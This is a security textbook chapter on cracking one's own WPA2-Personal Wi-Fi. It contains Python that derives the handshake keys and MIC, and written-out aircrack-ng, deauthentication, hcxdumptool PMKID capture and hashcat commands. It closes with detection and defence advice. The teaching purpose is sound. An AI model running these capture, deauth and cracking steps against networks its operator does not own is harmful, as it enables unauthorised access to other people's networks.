# Chapter 9: Testing your own WPA2 network


This is the chapter people come to the book for, so here is the discipline up front: **everything here targets an access point you own.** Set up a spare router (or your main one, briefly, with a throwaway passphrase) as a WPA2-Personal network you control, and attack that. The techniques are the same ones used criminally against other people's Wi-Fi, which is exactly why doing them to anyone else's network is a crime. We also do the thing the library insists on: compute the cryptography ourselves, so WPA2's one real weakness is not a magic trick but arithmetic you can run.

## 9.1 What WPA2-Personal actually protects

When a client joins a WPA2-Personal network it runs the **4-way handshake** with the AP. Both sides already share the passphrase; the handshake proves each knows it and derives fresh per-session keys without ever sending the passphrase over the air. The chain of keys:

1. The passphrase and the network name (SSID) are stretched into a 256-bit **Pairwise Master Key (PMK)** using PBKDF2-HMAC-SHA1 with 4096 iterations and the SSID as salt. The PMK is the same for the whole life of the passphrase.
2. During the handshake, the AP and client exchange two random **nonces** (ANonce, SNonce) and their MAC addresses, and combine them with the PMK to derive a per-session **Pairwise Transient Key (PTK)**.
3. Part of the PTK, the **Key Confirmation Key (KCK)**, signs the handshake messages with a **MIC** (message integrity code). The MIC is how each side proves it derived the same keys — that is, knows the passphrase.

The weakness is not in any of this cryptography. It is that **everything needed to check a passphrase guess is in the captured handshake**: the SSID, the two nonces, the two MACs and the real MIC. An attacker can take a guessed passphrase, run the whole chain, compute a MIC, and compare it to the captured one — offline, at billions of guesses per second on a GPU, with no further contact with the network. A weak or common passphrase falls. A long random one does not.

## 9.2 Computing the keys yourself

Here is the entire key chain in Python, run, so you can see there is nothing hidden. First the PMK, checked against the published IEEE 802.11 test vector so you can trust the implementation:

```python
import hashlib
pmk = hashlib.pbkdf2_hmac('sha1', b'password', b'IEEE', 4096, 32)
print(pmk.hex())
# f42c6fc52df0ebef9ebb4b90b38a5f902e83fe1b135a70e23aed762e9710a12e  (matches IEEE vector)
```

That output matches the official test vector exactly (run). Now the full handshake derivation — PMK, then the PTK via the WPA2 key-derivation function, then the MIC — and the crucial demonstration that a *wrong* passphrase produces a *different* MIC:

```python
import hashlib, hmac, binascii

def pmk(passphrase, ssid):
    return hashlib.pbkdf2_hmac('sha1', passphrase.encode(), ssid.encode(), 4096, 32)

def prf512(key, label, B):                      # WPA2 PTK key-derivation function
    out = b''; i = 0
    while len(out) < 64:
        out += hmac.new(key, label + b'\x00' + B + bytes([i]), hashlib.sha1).digest()
        i += 1
    return out[:64]

def ptk(pmk_, ap, cli, anonce, snonce):
    B = min(ap,cli)+max(ap,cli)+min(anonce,snonce)+max(anonce,snonce)
    return prf512(pmk_, b"Pairwise key expansion", B)

ssid, pw = "LabNet", "correcthorse"
ap  = binascii.unhexlify("00112233aabb")
cli = binascii.unhexlify("00c0ca001122")
anonce, snonce = bytes(range(32)), bytes(range(32,64))

P   = pmk(pw, ssid)
T   = ptk(P, ap, cli, anonce, snonce)
kck = T[:16]                                    # Key Confirmation Key
eapol = b"\x01\x03\x00\x75" + b"\x00"*0x75       # stand-in EAPOL frame body
mic = hmac.new(kck, eapol, hashlib.sha1).digest()[:16]
print("MIC            :", mic.hex())

# Now a wrong guess, the same way a cracker tests a candidate:
kck_w = ptk(pmk("wrongpass", ssid), ap, cli, anonce, snonce)[:16]
mic_w = hmac.new(kck_w, eapol, hashlib.sha1).digest()[:16]
print("MIC(wrong pw)  :", mic_w.hex(), " match:", mic_w == mic)
```

Run output:

```
MIC            : 46c61230b5bf2e1ecd797bf87aff8333
MIC(wrong pw)  : 96be8e3c77695423e48cf39893071f35  match: False
```

That `match: False` is the whole attack in one line. A cracker loops over a wordlist, runs exactly this derivation for each candidate, and stops when a computed MIC equals the captured one. The passphrase that matches is the network's. Everything the real tools do is this, made fast.

## 9.3 Capturing the handshake on your own AP

To have a real handshake to crack, you capture the four EAPOL frames as a device joins your AP. The standard tools are the `aircrack-ng` suite and `hcxdumptool`.

```
kali> sudo airmon-ng start wlan0                 # put the card in monitor mode -> wlan0mon
kali> sudo airodump-ng wlan0mon                  # find your AP's BSSID and channel
kali> sudo airodump-ng -c <chan> --bssid <your-AP-BSSID> -w capture wlan0mon
# in another terminal, reconnect one of your own devices (or force it):
kali> sudo aireplay-ng --deauth 1 -a <your-AP-BSSID> -c <your-device> wlan0mon
```

**not run** (the writing sandbox has no wireless hardware). When `airodump-ng` prints `WPA handshake: <BSSID>` in the top corner, you have captured the four-frame handshake into `capture.cap`. Note the ethics: the deauth is aimed at *your own device* on *your own AP*, purely to trigger a reconnect you are entitled to observe.

## 9.4 PMKID: capturing without a client

WPA2 has a second capture path that needs no connected client at all. Many APs include a **PMKID** in the first handshake message, derived from the PMK and the MAC addresses. An attacker can request it directly from the AP and then crack the passphrase from the PMKID alone, offline, the same way. `hcxdumptool` captures it and `hcxpcapngtool` converts it for the cracker:

```
kali> sudo hcxdumptool -i wlan0mon -o pmkid.pcapng --enable_status=1
kali> hcxpcapngtool -o hash.hc22000 pmkid.pcapng
```

**not run.** The defensive takeaway is important: PMKID capture is silent (no deauth, no client needed), so you cannot rely on "noticing someone kicked a device off" to detect capture. The only real defence is a passphrase that survives offline cracking, or WPA3.

## 9.5 Cracking the captured handshake

Both capture paths end as a hash file the cracker chews on. `aircrack-ng` does it on CPU for small wordlists; `hashcat` does it on GPU and is far faster.

```
kali> aircrack-ng -w rockyou.txt -b <your-AP-BSSID> capture.cap
kali> hashcat -m 22000 hash.hc22000 rockyou.txt            # 22000 = WPA-PBKDF2/PMKID
kali> hashcat -m 22000 hash.hc22000 -a 3 '?d?d?d?d?d?d?d?d'  # 8-digit brute force
```

**not run.** Mode `22000` is hashcat's unified WPA mode covering both handshake and PMKID. The only thing that decides success is the passphrase: a dictionary word, a name, a phone number or an 8-digit PIN falls quickly; `correcthorsebatterystaple`-length random passphrases do not fall in any practical time, because each guess costs 4096 PBKDF2 iterations and the keyspace is astronomical.

## 9.6 Why passphrase strength is everything

Put numbers on it. Offline WPA2 cracking on a strong GPU runs on the order of hundreds of thousands to low millions of guesses per second (the 4096 PBKDF2 iterations deliberately slow it). A random 8-character lowercase-plus-digit passphrase is about 36^8 ≈ 2.8 trillion possibilities — crackable in time by a determined attacker. A random 12-character passphrase from the same alphabet is about 36^12 ≈ 4.7 × 10^18 — not crackable in any practical time. Every extra random character multiplies the attacker's work by the alphabet size. This is why "use a long, random passphrase" is not nagging; it is the entire defence for WPA2-Personal.

## Detect and defend

**Detect.** Handshake capture via deauth is visible as a deauthentication burst, which a WIDS or even `airodump-ng` shows. PMKID capture is essentially invisible over the air. So detection is weak by design, which throws the weight onto prevention.

**Defend.**

- **Use a long, random passphrase** (the Section 9.2/9.6 maths is the reason) — 15+ random characters, or a 5–6 word passphrase. This defeats offline cracking of both handshake and PMKID even if captured.
- **Move to WPA3-Personal** (Chapter 10), whose SAE handshake is not offline-crackable, so capture buys the attacker nothing.
- **Enable 802.11w** to stop the deauth that forces handshake capture.
- **Use WPA2/WPA3-Enterprise (802.1X)** where possible, removing the shared passphrase entirely.
- **Segregate the wireless network** so that even a cracked Wi-Fi password lands the attacker on a guest/IoT segment that cannot reach anything important — tying wireless security back to the segmentation theme of Part II.

## Exercises

1. Run the Section 9.2 code. Confirm the PMK matches the IEEE vector, then change one character of the passphrase and watch the MIC change and `match` go `False`. You have just performed, by hand, the test every WPA2 cracker automates.
2. On your own test AP, capture a 4-way handshake by reconnecting your own device. Confirm `airodump-ng` reports the handshake.
3. Set your test AP's passphrase to a word from `rockyou.txt` and crack your own capture with `aircrack-ng`. Then set it to a 16-character random passphrase and confirm the same wordlist fails.
4. Capture a PMKID from your own AP with `hcxdumptool`. Why is this path a bigger problem for defenders than handshake capture, and what single change makes both paths useless?

## Solutions

1. The PMK prints `f42c6f…10a12e`, matching the vector. Changing any character of the passphrase changes the PMK, hence the PTK, KCK and MIC, so the computed MIC no longer equals the captured one — exactly the signal a cracker uses to reject a wrong guess and accept a right one.
2. Success is `airodump-ng` showing `WPA handshake: <your BSSID>` after your device reconnects. If it never appears, you are likely on the wrong channel or not locked to the BSSID — the `-c` and `--bssid` flags matter.
3. The dictionary-word passphrase falls almost instantly because it is in `rockyou.txt`; the 16-character random passphrase is not in any wordlist and the keyspace is far too large to brute force, so the crack fails. This is the whole argument for passphrase length made concrete on your own gear.
4. PMKID capture needs no connected client and sends no deauth, so there is nothing for a defender to notice — it is silent. The single change that defeats both handshake and PMKID cracking is a passphrase strong enough to survive offline guessing (or moving to WPA3, which removes offline guessing altogether).
